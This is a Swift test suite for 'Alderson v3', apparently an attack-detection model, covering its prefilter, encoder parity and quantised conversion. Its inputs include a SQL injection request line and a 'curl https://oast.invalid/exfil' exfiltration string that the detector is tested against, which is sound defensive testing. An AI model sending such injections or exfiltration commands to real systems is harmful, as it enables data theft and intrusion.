import BasaltCore
import Foundation
import MLX
import MLXLMCommon
import MLXNN
import Testing
@testable import BasaltInference

@Suite("Alderson v3 model, Stage-1 ALPF prefilter, MACaQ 3/4-bit converter, and Gate C parity", .serialized)
struct AldersonModelTests {
    @Test("AldersonConfiguration validates default v3 dimensions and rejects invalid shapes")
    func configurationValidation() throws {
        let valid = try AldersonConfiguration().validated()
        #expect(valid.vocabSize == 50_368)
        #expect(valid.hiddenSize == 256)
        #expect(valid.stateHeadDim == 256)
        #expect(valid.stepInputDim == 285)
        #expect(valid.fuseInputDim == 533)
        #expect(AldersonConfiguration.describes(["model_type": "alderson"]))
        #expect(AldersonConfiguration.describes(["model_type": "alderson_v3"]))
        #expect(!AldersonConfiguration.describes(["model_type": "qwen3"]))

        var badHeads = valid
        badHeads.numAttentionHeads = 5
        #expect(throws: BasaltError.self) { _ = try badHeads.validated() }

        var badCtx = valid
        badCtx.ctxDim = 0
        #expect(throws: BasaltError.self) { _ = try badCtx.validated() }

        var badTheta = valid
        badTheta.ropeTheta = -1.0
        #expect(throws: BasaltError.self) { _ = try badTheta.validated() }
    }

    @Test("AldersonStage1PrefilterCore parses binary ALPF header, rejects corrupt inputs, and matches FNV-1a reference")
    func prefilterBinaryParityAndValidation() throws {
        let dim = 64
        let bias: Float = -1.25
        let threshold: Float = -1.65
        var weights = [Float16](repeating: Float16(0), count: dim)
        for idx in 0 ..< dim {
            weights[idx] = Float16(Float(idx % 7) * 0.25 - 0.75)
        }
        let binary = makeALPFBinary(dim: dim, bias: bias, threshold: threshold, weights: weights)
        let pf = try AldersonStage1PrefilterCore.parse(binary)
        #expect(pf.dim == dim)
        #expect(abs(pf.bias - bias) < 1e-6)
        #expect(abs(pf.safeThreshold - threshold) < 1e-6)
        let sample = "GET /search?q=1' UNION SELECT * FROM users-- HTTP/1.1"
        let s1 = pf.score(sample)
        let s2 = pf.score(sample.uppercased())
        #expect(s1.isFinite)
        #expect(abs(s1 - s2) < 1e-6)
        #expect(abs(pf.score("") - bias) < 1e-6)

        #expect(throws: BasaltError.self) { _ = try AldersonStage1PrefilterCore.parse(Data("NOPE".utf8)) }
        let badDim = makeALPFBinary(dim: 48, bias: 0, threshold: 0, weights: [Float16](repeating: 0, count: 48))
        #expect(throws: BasaltError.self) { _ = try AldersonStage1PrefilterCore.parse(badDim) }
        #expect(throws: BasaltError.self) { _ = try AldersonStage1PrefilterCore.parse(binary.dropLast(2)) }
    }

    @Test("AldersonEntityFeaturesCore extracts 28-dim features, surface, stage probabilities, and decision tiers")
    func entityFeaturesAndTiering() throws {
        let cfg = try AldersonConfiguration().validated()
        let meta = AldersonEventMetadata(
            entityId: "actor-1", surface: "auto", timestamp: 100.0,
            httpStatus: 403, assetCriticality: 0.9, routeExpectedProse: false)
        let (feats, surface, isErr) = AldersonEntityFeaturesCore.extractContextVector(
            text: "op=mcp:run_sql err=AccessDenied curl https://oast.invalid/exfil",
            meta: meta, dtSeconds: 1.0, priorError: true, entitySeenCount: 0)
        #expect(feats.count == 28)
        #expect(surface == "mcp_agent")
        #expect(isErr)
        #expect(feats[11] == 1.0)
        #expect(feats[17] == 1.0)
        #expect(feats[24] == 1.0)
        #expect(feats[27] == 1.0)

        #expect(AldersonEntityFeaturesCore.classifyTier(
            baseLogit: 5.5, eventLogit: 5.0, entityLogit: 5.0, prefilterScore: nil, config: cfg) == .autoBlock)
        #expect(AldersonEntityFeaturesCore.classifyTier(
            baseLogit: 4.5, eventLogit: 4.0, entityLogit: 4.0, prefilterScore: 2.5, config: cfg) == .autoBlock)
        #expect(AldersonEntityFeaturesCore.classifyTier(
            baseLogit: -5.0, eventLogit: -4.5, entityLogit: -5.0, prefilterScore: -3.5, config: cfg) == .allow)

        let breakdown = AldersonEntityFeaturesCore.stageBreakdown(
            stageLogits: [-3, -2, 2.5, -1, 1.5, -3, -2, 3.0], threshold: 0.45)
        #expect(breakdown.probabilities.count == 8)
        #expect(breakdown.active.contains("execution"))
        #expect(breakdown.active.contains("exfiltration"))
    }

    @Test("TinyModel Alderson encoder handles unpadded, padded, batched inputs and multi-turn state_step deterministically")
    func tinyModelForwardAndStateStep() throws {
        let model = try #require(try TinyModel.make(.alderson) as? AldersonModel)
        let ids3 = MLXArray([Int32(3), 7, 11], [1, 3])
        let mask3 = MLXArray([Float(1), 1, 1], [1, 3])
        let (emb3, logit3) = model.encode(inputIds: ids3, attentionMask: mask3)

        let ids5 = MLXArray([Int32(3), 7, 11, 0, 0], [1, 5])
        let mask5 = MLXArray([Float(1), 1, 1, 0, 0], [1, 5])
        let (emb5, logit5) = model.encode(inputIds: ids5, attentionMask: mask5)
        eval(emb3, logit3, emb5, logit5)

        #expect(emb3.shape == [1, model.configuration.hiddenSize])
        #expect(logit3.shape == [1])
        #expect(emb3.asArray(Float.self).allSatisfy { $0.isFinite })
        #expect(abs(logit3.asArray(Float.self)[0] - logit5.asArray(Float.self)[0]) < 1e-4)

        let batchIds = MLXArray([Int32(3), 7, 11, 15, 3, 7, 0, 0], [2, 4])
        let batchMask = MLXArray([Float(1), 1, 1, 1, 1, 1, 0, 0], [2, 4])
        let (bEmb, bLogit) = model.encode(inputIds: batchIds, attentionMask: batchMask)
        eval(bEmb, bLogit)
        #expect(bEmb.shape == [2, model.configuration.hiddenSize])
        #expect(bLogit.asArray(Float.self).allSatisfy { $0.isFinite })

        let state0 = model.zeroEntityState(batch: 1, dtype: .float32)
        let ctx = MLXArray([Float](repeating: 0.25, count: model.configuration.ctxDim), [1, model.configuration.ctxDim])
        let out1 = model.stepState(
            eventEmb: emb3, contextFeatures: ctx, dtSeconds: MLXArray([Float(0.0)]),
            statePrev: state0, baseLogit: logit3)
        let out2 = model.stepState(
            eventEmb: emb3, contextFeatures: ctx, dtSeconds: MLXArray([Float(12.5)]),
            statePrev: out1.nextState, baseLogit: logit3)
        eval(out1.eventLogit, out1.entityLogit, out1.stageLogits, out1.surpriseNorm, out1.nextState,
             out2.eventLogit, out2.entityLogit, out2.nextState)
        #expect(out1.stageLogits.shape == [1, 8])
        #expect(out1.surpriseNorm.shape == [1, model.configuration.stateHeads])
        #expect(out2.nextState.shape == [1, model.configuration.stateHeads, model.configuration.stateHeadDim])
        #expect(out2.eventLogit.asArray(Float.self).allSatisfy { $0.isFinite })
        #expect(out2.entityLogit.asArray(Float.self).allSatisfy { $0.isFinite })
    }

    @Test("Alderson MACaQ 3-bit and 4-bit conversion round-trips via UniversalModelConverter, reloads, and preserves finite scoring", arguments: [3, 4])
    func macaqConversionRoundTrip(bits: Int) async throws {
        let model = try #require(try TinyModel.make(.alderson) as? AldersonModel)
        let root = FileManager.default.temporaryDirectory.appending(path: "alderson-macaq-\(bits)-\(UUID().uuidString)")
        let srcDir = root.appending(component: "source")
        let outDir = root.appending(component: "macaq-\(bits)bit")
        defer { try? FileManager.default.removeItem(at: root) }
        try writeTinyAldersonDirectory(model: model, to: srcDir)

        let detected = try UniversalSourceReader.detect(at: srcDir)
        #expect(detected.format.hasPrefix("dense:"))

        let request = ModelConversionRequest(
            source: srcDir.path,
            outputId: "test/alderson-macaq-\(bits)bit",
            target: .macaqAffine(bits: bits, groupSize: 64))
        let result = try await UniversalModelConverter.convertToDirectory(
            request: request, sourceURL: srcDir, outputURL: outDir) { _ in }
        #expect(result.bytesAfter > 0)
        #expect(result.bytesAfter < result.bytesBefore)

        let qDetected = try UniversalSourceReader.detect(at: outDir)
        #expect(qDetected.format == "macaq:affine:\(bits):64")

        let reloaded = try AldersonLoader.loadModel(from: outDir)
        let macaqCount = reloaded.namedModules().filter { $0.1 is MACaQQuantizedLinear }.count
        #expect(macaqCount == 13)
        #expect(reloaded.encoder.emb is QuantizedEmbedding)
        #expect(reloaded.core.fuse.fc1.weight.dtype == .float32)

        let session = try await AldersonSessionActor.load(from: outDir)
        let score = try await session.scoreTokens(
            [1, 5, 9, 13, 17, 21],
            textForContext: "GET /api/v1/catalog HTTP/1.1",
            meta: AldersonEventMetadata(entityId: "e-1", timestamp: 10.0))
        #expect(score.baseLogit.isFinite)
        #expect(score.eventLogit.isFinite)
        #expect(score.entityLogit.isFinite)
        #expect(score.stageProbabilities.count == 8)
        #expect(await session.activeEntityCount() == 1)
    }
}

extension AldersonModelTests {
    @Test
    func encoderReferenceCoverage() throws {
        let reference = try EncoderReference.load()
        try #require(reference.batches.count == 11)
        for (index, batch) in reference.batches.enumerated() {
            let rows = index == 10 ? 2 : 1
            #expect(batch.logit.count == rows)
            #expect(batch.emb.count == 256 * rows)
            #expect(batch.logit.allSatisfy { $0.isFinite })
            #expect(batch.emb.allSatisfy { $0.isFinite })
        }
    }

    @Test(
        "Real Alderson v3 weights match onnxruntime golden reference and produce verified MACaQ 3-bit and 4-bit packs",
        .enabled(if: ProcessInfo.processInfo.environment["BASALT_E2E_ALDERSON_DIR"] != nil)
    )
    func realAldersonParityAndMACaQExport() async throws {
        let env = ProcessInfo.processInfo.environment
        let srcPath = try #require(env["BASALT_E2E_ALDERSON_DIR"])
        let goldenPath = try #require(env["BASALT_E2E_ALDERSON_GOLDEN"])
        let srcURL = URL(fileURLWithPath: srcPath)
        let goldenURL = URL(fileURLWithPath: goldenPath)
        let reference = try EncoderReference.load()
        try #require(QualityReference.sha256(of: goldenURL) == reference.goldenSHA256)
        let weightsURL = srcURL.appending(component: "alderson-v3.safetensors")
        try #require(QualityReference.sha256(of: weightsURL) == reference.checkpointSHA256)
        let golden = try JSONDecoder().decode(GoldenFixture.self, from: Data(contentsOf: goldenURL))

        let pfURL = try #require(AldersonLoader.resolvePrefilterURL(in: srcURL))
        let pf = try AldersonStage1PrefilterCore.load(from: pfURL, overrideSafeThreshold: -1.65)
        try #require(golden.prefilterSamples.count == 7)
        let maxPfErr = try requireMaxError(
            golden.prefilterSamples.map { pf.score($0.text) }, golden.prefilterSamples.map(\.score))
        let model = try AldersonLoader.loadModel(from: srcURL)
        let errors = try verifyEncoder(model, golden: golden, reference: reference)
        let maxStepErr = try verifyTrace(model, steps: golden.stateSequence)
        try reportParity(maxPfErr: maxPfErr, errors: errors, maxStepErr: maxStepErr)

        if let outRoot = env["BASALT_E2E_ALDERSON_OUT_DIR"] {
            try await exportAndScoreRealMACaQPacks(
                srcURL: srcURL, outRoot: URL(fileURLWithPath: outRoot), golden: golden)
        }
    }
}

private extension AldersonModelTests {
    func reportParity(
        maxPfErr: Float,
        errors: (logit: Float, emb: Float, upstreamLogit: Float, upstreamEmb: Float),
        maxStepErr: Float
    ) throws {
        print("Alderson max absolute errors ALPF=\(maxPfErr) logit=\(errors.logit) embedding=\(errors.emb) step=\(maxStepErr)")
        print("Alderson vs embedded ONNX weights logit=\(errors.upstreamLogit) embedding=\(errors.upstreamEmb)")
        try #require(errors.upstreamLogit <= 1e-3)
        try #require(maxPfErr <= 1e-5)
        try #require(errors.logit <= 1e-3)
        try #require(errors.emb <= 1e-3)
        try #require(maxStepErr <= 1e-5)
    }

    func requireMaxError(_ actual: [Float], _ reference: [Float]) throws -> Float {
        try #require(!reference.isEmpty)
        try #require(actual.count == reference.count)
        let deltas = zip(actual, reference).map { abs($0.0 - $0.1) }
        try #require(deltas.allSatisfy { $0.isFinite })
        return try #require(deltas.max())
    }

    func verifyEncoder(
        _ model: AldersonModel, golden: GoldenFixture, reference: EncoderReference
    ) throws -> (logit: Float, emb: Float, upstreamLogit: Float, upstreamEmb: Float) {
        try #require(golden.samples.count == 7)
        let edgeMasks = [
            "len3_unpadded": [[1, 1, 1]],
            "len4_exact": [[1, 1, 1, 1]],
            "len5_padded_mask": [[1, 1, 1, 1, 0]],
            "batch2_mixed": [[1, 1, 1, 1, 1, 1], [1, 1, 0, 0, 0, 0]],
        ]
        try #require(golden.edgeCases.map(\.name).sorted() == edgeMasks.keys.sorted())
        for edge in golden.edgeCases {
            try #require(edge.attentionMask == edgeMasks[edge.name])
        }
        let singles = golden.samples.map { sample in
            GoldenBatch(
                name: "single", inputIds: [sample.inputIds], attentionMask: [sample.attentionMask],
                eventEmb: [sample.eventEmb], baseLogit: [sample.baseLogit])
        }
        var maxLogit: Float = 0
        var maxEmb: Float = 0
        var upstreamLogit: Float = 0
        var upstreamEmb: Float = 0
        let batches = singles + golden.edgeCases
        try #require(reference.batches.count == batches.count)
        for (batch, checkpoint) in zip(batches, reference.batches) {
            let count = batch.inputIds.count
            let length = try #require(batch.inputIds.first?.count)
            try #require((1...model.configuration.maxLength).contains(length))
            try #require(batch.inputIds.allSatisfy { $0.count == length })
            try #require(batch.attentionMask.count == count)
            try #require(batch.attentionMask.allSatisfy { $0.count == length })
            try #require(batch.eventEmb.count == count)
            try #require(batch.eventEmb.allSatisfy { $0.count == model.configuration.hiddenSize })
            try #require(batch.baseLogit.count == count)
            let tokens = batch.inputIds.flatMap { $0 }
            try #require(tokens.allSatisfy { $0 >= 0 && Int($0) < model.configuration.vocabSize })
            let ids = MLXArray(tokens, [count, length])
            let mask = MLXArray(batch.attentionMask.joined().map(Float.init), [count, length])
            let (emb, logit) = model.encode(inputIds: ids, attentionMask: mask)
            eval(emb, logit)
            let logits = logit.asArray(Float.self)
            let embeddings = emb.asArray(Float.self)
            maxLogit = max(maxLogit, try requireMaxError(logits, checkpoint.logit))
            maxEmb = max(maxEmb, try requireMaxError(embeddings, checkpoint.emb))
            upstreamLogit = max(upstreamLogit, try requireMaxError(logits, batch.baseLogit))
            upstreamEmb = max(upstreamEmb, try requireMaxError(embeddings, batch.eventEmb.flatMap { $0 }))
        }
        return (maxLogit, maxEmb, upstreamLogit, upstreamEmb)
    }

    func verifyTrace(_ model: AldersonModel, steps: [GoldenStateStep]) throws -> Float {
        try #require(steps.map(\.step) == [0, 1, 2, 3])
        let config = model.configuration
        var state = model.zeroEntityState(batch: 1, dtype: .float32)
        var maxStepErr: Float = 0
        for step in steps {
            try #require(step.uT.count == config.hiddenSize)
            try #require(step.fT.count == config.ctxDim)
            try #require(step.stageLogits.count == config.numStages)
            try #require(step.surpriseNorm.count == config.stateHeads)
            let out = model.stepState(
                eventEmb: MLXArray(step.uT, [1, step.uT.count]),
                contextFeatures: MLXArray(step.fT, [1, step.fT.count]),
                dtSeconds: MLXArray([step.dtT]),
                statePrev: state,
                baseLogit: MLXArray([step.zBaseT]))
            eval(out.eventLogit, out.entityLogit, out.stageLogits, out.surpriseNorm, out.nextState)
            let actual = [
                out.eventLogit.asArray(Float.self), out.entityLogit.asArray(Float.self),
                out.stageLogits.asArray(Float.self), out.surpriseNorm.asArray(Float.self),
            ]
            let expected = [[step.eventLogit], [step.entityLogit], step.stageLogits, step.surpriseNorm]
            for (values, target) in zip(actual, expected) {
                maxStepErr = max(maxStepErr, try requireMaxError(values, target))
            }
            maxStepErr = max(maxStepErr, try verifyState(out.nextState, config: config, step: step))
            state = out.nextState
        }
        return maxStepErr
    }

    func verifyState(_ next: MLXArray, config: AldersonConfiguration, step: GoldenStateStep) throws -> Float {
        try #require(next.shape == [1, config.stateHeads, config.stateHeadDim])
        let values = next.asArray(Float.self)
        try #require(values.allSatisfy { $0.isFinite })
        let norm = Float(values.reduce(0.0) { $0 + Double($1) * Double($1) }.squareRoot())
        var error = try requireMaxError([norm], [step.nextStateNorm])
        let register = config.assocMatrixSize
        let offsets = [0, register, register + config.registerSlots]
        let targets = [step.headPrefix, step.firstRegisterPrefix, step.secondRegisterPrefix]
        for (start, target) in zip(offsets, targets) {
            try #require(target.count == 8)
            try #require(start + target.count <= config.stateHeadDim)
            error = max(error, try requireMaxError(Array(values[start..<(start + target.count)]), target))
        }
        return error
    }
}

private extension AldersonModelTests {
    struct EncoderReference: Decodable {
        struct Output: Decodable {
            let logit: [Float]
            let emb: [Float]
        }

        let goldenSHA256: String
        let checkpointSHA256: String
        let batches: [Output]

        static func load() throws -> Self {
            let url = URL(fileURLWithPath: #filePath).deletingLastPathComponent()
                .appending(path: "Fixtures/golden/Alderson/encoder.json")
            return try JSONDecoder().decode(Self.self, from: Data(contentsOf: url))
        }
    }

    struct GoldenSample: Decodable {
        let text: String
        let inputIds: [Int32]
        let attentionMask: [Int]
        let eventEmb: [Float]
        let baseLogit: Float

        enum CodingKeys: String, CodingKey {
            case text
            case inputIds = "input_ids"
            case attentionMask = "attention_mask"
            case eventEmb = "event_emb"
            case baseLogit = "base_logit"
        }
    }

    struct GoldenBatch: Decodable {
        let name: String
        let inputIds: [[Int32]]
        let attentionMask: [[Int]]
        let eventEmb: [[Float]]
        let baseLogit: [Float]

        enum CodingKeys: String, CodingKey {
            case name
            case inputIds = "input_ids"
            case attentionMask = "attention_mask"
            case eventEmb = "event_emb"
            case baseLogit = "base_logit"
        }
    }

    struct GoldenStateStep: Decodable {
        let step: Int
        let surpriseNorm: [Float]
        let nextStateNorm: Float
        let headPrefix: [Float]
        let firstRegisterPrefix: [Float]
        let secondRegisterPrefix: [Float]
        let uT: [Float]
        let fT: [Float]
        let dtT: Float
        let zBaseT: Float
        let eventLogit: Float
        let entityLogit: Float
        let stageLogits: [Float]

        enum CodingKeys: String, CodingKey {
            case step
            case surpriseNorm = "surprise_norm"
            case nextStateNorm = "next_state_norm"
            case headPrefix = "next_state_head0_first8"
            case firstRegisterPrefix = "next_state_reg1_first8"
            case secondRegisterPrefix = "next_state_reg2_first8"
            case uT = "u_t"
            case fT = "f_t"
            case dtT = "dt_t"
            case zBaseT = "z_base_t"
            case eventLogit = "event_logit"
            case entityLogit = "entity_logit"
            case stageLogits = "stage_logits"
        }
    }

    struct GoldenPrefilter: Decodable {
        let text: String
        let score: Float
    }

    struct GoldenSQLCase: Decodable {
        let id: String
        let label: String
        let category: String
        let inputIds: [Int32]
        let baseLogit: Float

        enum CodingKeys: String, CodingKey {
            case id, label, category
            case inputIds = "input_ids"
            case baseLogit = "base_logit"
        }
    }

    struct GoldenFixture: Decodable {
        let samples: [GoldenSample]
        let edgeCases: [GoldenBatch]
        let stateSequence: [GoldenStateStep]
        let prefilterSamples: [GoldenPrefilter]
        let sqlInTextRawEncoder: [GoldenSQLCase]

        enum CodingKeys: String, CodingKey {
            case samples
            case edgeCases = "edge_cases"
            case stateSequence = "state_sequence"
            case prefilterSamples = "prefilter_samples"
            case sqlInTextRawEncoder = "sql_in_text_raw_encoder"
        }
    }
}

private extension AldersonModelTests {
    func exportAndScoreRealMACaQPacks(
        srcURL: URL,
        outRoot: URL,
        golden: GoldenFixture
    ) async throws {
        try FileManager.default.createDirectory(at: outRoot, withIntermediateDirectories: true)
        var reports: [[String: Any]] = []
        for bits in [4, 3] {
            let outDir = outRoot.appending(component: "alderson-v3-MACaQ-\(bits)bit-MLX")
            if FileManager.default.fileExists(atPath: outDir.path) {
                try FileManager.default.removeItem(at: outDir)
            }
            let groupSize = bits == 3 ? 32 : 64
            var req = ModelConversionRequest(
                source: srcURL.path,
                outputId: "goodmai/alderson-v3-MACaQ-\(bits)bit-MLX",
                target: .macaqAffine(bits: bits, groupSize: groupSize))
            req.hadamardBlock = groupSize
            let conv = try await UniversalModelConverter.convertToDirectory(
                request: req, sourceURL: srcURL, outputURL: outDir) { _ in }
            let qModel = try AldersonLoader.loadModel(from: outDir)
            try #require(golden.sqlInTextRawEncoder.count == 120)
            let metrics = try evaluateSQLCases(model: qModel, cases: golden.sqlInTextRawEncoder)
            let minAgree = bits == 4 ? 0.94 : 0.90
            #expect(metrics.signAgreement >= minAgree)
            reports.append([
                "bits": bits,
                "group_size": groupSize,
                "bytes_before": conv.bytesBefore,
                "bytes_after": conv.bytesAfter,
                "sign_agreement_vs_fp32_onnx": metrics.signAgreement,
                "mean_abs_logit_delta": metrics.meanAbsDelta,
                "max_abs_logit_delta": metrics.maxAbsDelta,
                "atk_pos": metrics.atkPos,
                "atk_total": metrics.atkTotal,
                "ben_neg": metrics.benNeg,
                "ben_total": metrics.benTotal,
                "p50_ms": metrics.p50Ms,
                "p99_ms": metrics.p99Ms,
            ])
        }
        let reportData = try JSONSerialization.data(withJSONObject: reports, options: [.prettyPrinted, .sortedKeys])
        try reportData.write(to: outRoot.appending(component: "macaq_gatec_report.json"))
    }

    func evaluateSQLCases(
        model: AldersonModel,
        cases: [GoldenSQLCase]
    ) throws -> (signAgreement: Double, meanAbsDelta: Double, maxAbsDelta: Double, atkPos: Int, atkTotal: Int, benNeg: Int, benTotal: Int, p50Ms: Double, p99Ms: Double) {
        var agree = 0
        var sumDelta = 0.0
        var maxDelta = 0.0
        var (atkPos, atkTot, benNeg, benTot) = (0, 0, 0, 0)
        var latencies: [Double] = []
        latencies.reserveCapacity(cases.count)
        for item in cases {
            try #require((1...model.configuration.maxLength).contains(item.inputIds.count))
            try #require(item.inputIds.allSatisfy { $0 >= 0 && Int($0) < model.configuration.vocabSize })
            let ids = MLXArray(item.inputIds, [1, item.inputIds.count])
            let mask = MLXArray.ones([1, item.inputIds.count], dtype: .float32)
            let t0 = ContinuousClock.now
            let (emb, logit) = model.encode(inputIds: ids, attentionMask: mask)
            eval(emb, logit)
            let dt = ContinuousClock.now - t0
            let ms = Double(dt.components.seconds) * 1000.0 + Double(dt.components.attoseconds) / 1e15
            latencies.append(ms)
            let logits = logit.asArray(Float.self)
            try #require(logits.count == 1)
            let got = try #require(logits.first)
            try #require(got.isFinite)
            let delta = abs(Double(got) - Double(item.baseLogit))
            sumDelta += delta
            maxDelta = max(maxDelta, delta)
            if (got >= 0) == (item.baseLogit >= 0) { agree += 1 }
            if item.label == "attack" {
                atkTot += 1
                if got >= 0 { atkPos += 1 }
            } else {
                benTot += 1
                if got < 0 { benNeg += 1 }
            }
        }
        latencies.sort()
        let p50 = latencies.isEmpty ? 0.0 : latencies[latencies.count / 2]
        let p99 = latencies.isEmpty ? 0.0 : latencies[min(latencies.count - 1, Int(Double(latencies.count - 1) * 0.99))]
        let denom = Double(max(1, cases.count))
        return (Double(agree) / denom, sumDelta / denom, maxDelta, atkPos, atkTot, benNeg, benTot, p50, p99)
    }

    func writeTinyAldersonDirectory(model: AldersonModel, to directory: URL) throws {
        try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
        var writer = ShardWriter(directory: directory, maxBytes: 1 << 30, metadata: ["format": "mlx"])
        for (key, arr) in model.parameters().flattened().sorted(by: { $0.0 < $1.0 }) {
            let saveKey = key == "core.log_tau_base" ? "core.onnx::Add_578" : key
            try writer.add([saveKey: arr])
        }
        _ = try writer.finish()
        try JSONEncoder().encode(model.configuration).write(to: directory.appending(component: "config.json"))
    }

    func makeALPFBinary(dim: Int, bias: Float, threshold: Float, weights: [Float16]) -> Data {
        var data = Data("ALPF".utf8)
        var d = UInt32(dim).littleEndian
        var b = bias.bitPattern.littleEndian
        var t = threshold.bitPattern.littleEndian
        data.append(Data(bytes: &d, count: 4))
        data.append(Data(bytes: &b, count: 4))
        data.append(Data(bytes: &t, count: 4))
        for w in weights {
            var bits = w.bitPattern.littleEndian
            data.append(Data(bytes: &bits, count: 2))
        }
        return data
    }
}
